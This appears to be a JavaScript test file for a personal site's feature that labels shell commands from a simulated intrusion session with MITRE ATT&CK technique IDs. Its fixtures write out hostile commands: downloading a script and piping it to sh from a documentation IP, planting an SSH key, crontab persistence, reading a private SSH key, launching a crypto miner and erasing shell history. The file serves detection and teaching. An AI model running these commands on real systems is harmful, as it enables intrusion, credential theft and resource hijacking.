// SPDX-FileCopyrightText: Copyright the personal-site contributors
// SPDX-License-Identifier: MIT

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { techniquesFor, SESSION, tacticTally, TACTICS } from '../src/scripts/shell-attack.js';

const ids = (c) => techniquesFor(c).map((t) => t.id);

test('techniquesFor: cada padrão dá a sua técnica ATT&CK', () => {
  assert.deepEqual(ids('uname -a'), ['T1082']);
  assert.deepEqual(ids('uname -srma'), ['T1082']);
  assert.deepEqual(ids('cat /proc/cpuinfo | grep name | wc -l'), ['T1082']);
  assert.deepEqual(ids('wget http://203.0.113.7/x.sh'), ['T1105']);
  assert.deepEqual(ids('curl -s http://203.0.113.7/k | sh'), ['T1105', 'T1059.004']);
  assert.deepEqual(ids('chmod +x x.sh'), ['T1222.002']);
  assert.deepEqual(ids('chmod 777 /tmp/.x'), ['T1222.002']);
  assert.deepEqual(ids('echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys'), ['T1098.004']);
  assert.deepEqual(ids('(crontab -l; echo "* * * * * x") | crontab -'), ['T1053.003']);
  assert.deepEqual(ids('cat ~/.ssh/id_rsa'), ['T1552.004']);
  assert.deepEqual(ids('./xmrig -o stratum+tcp://203.0.113.9:3333'), ['T1496']);
  assert.deepEqual(ids('history -c'), ['T1070.003']);
  assert.deepEqual(ids('unset HISTFILE'), ['T1070.003']);
});

test('techniquesFor: sem padrão claro, nenhuma técnica — nunca um palpite', () => {
  for (const c of ['ls -la', 'cd /tmp; ls -la', 'cat README', 'wget --help', 'curl localhost',
    'echo hi | shasum', 'chmod', 'cat ~/.ssh/id_rsa.pub', 'uname', 'echo history', '', null]) {
    assert.deepEqual(ids(c), [], String(c));
  }
});

test('SESSION: cada comando com técnicas tem-nas; o da exploração não tem nenhuma', () => {
  const none = SESSION.filter((c) => ids(c).length === 0);
  assert.deepEqual(none, ['cd /tmp; ls -la']);
  // Só endereços de documentação (RFC 5737).
  for (const c of SESSION) for (const ip of c.match(/\d+\.\d+\.\d+\.\d+/g) ?? []) assert.match(ip, /^203\.0\.113\./);
});

test('tacticTally: a sessão acende 7 táticas, sem técnicas repetidas', () => {
  const t = tacticTally(SESSION);
  assert.deepEqual(t.map((x) => x.id), TACTICS.map((x) => x.id));
  assert.ok(t.every((x) => x.techniques.length > 0));
  assert.deepEqual(t.find((x) => x.id === 'TA0007').techniques, ['T1082']);
  assert.deepEqual(t.find((x) => x.id === 'TA0005').techniques, ['T1222.002', 'T1070.003']);
});
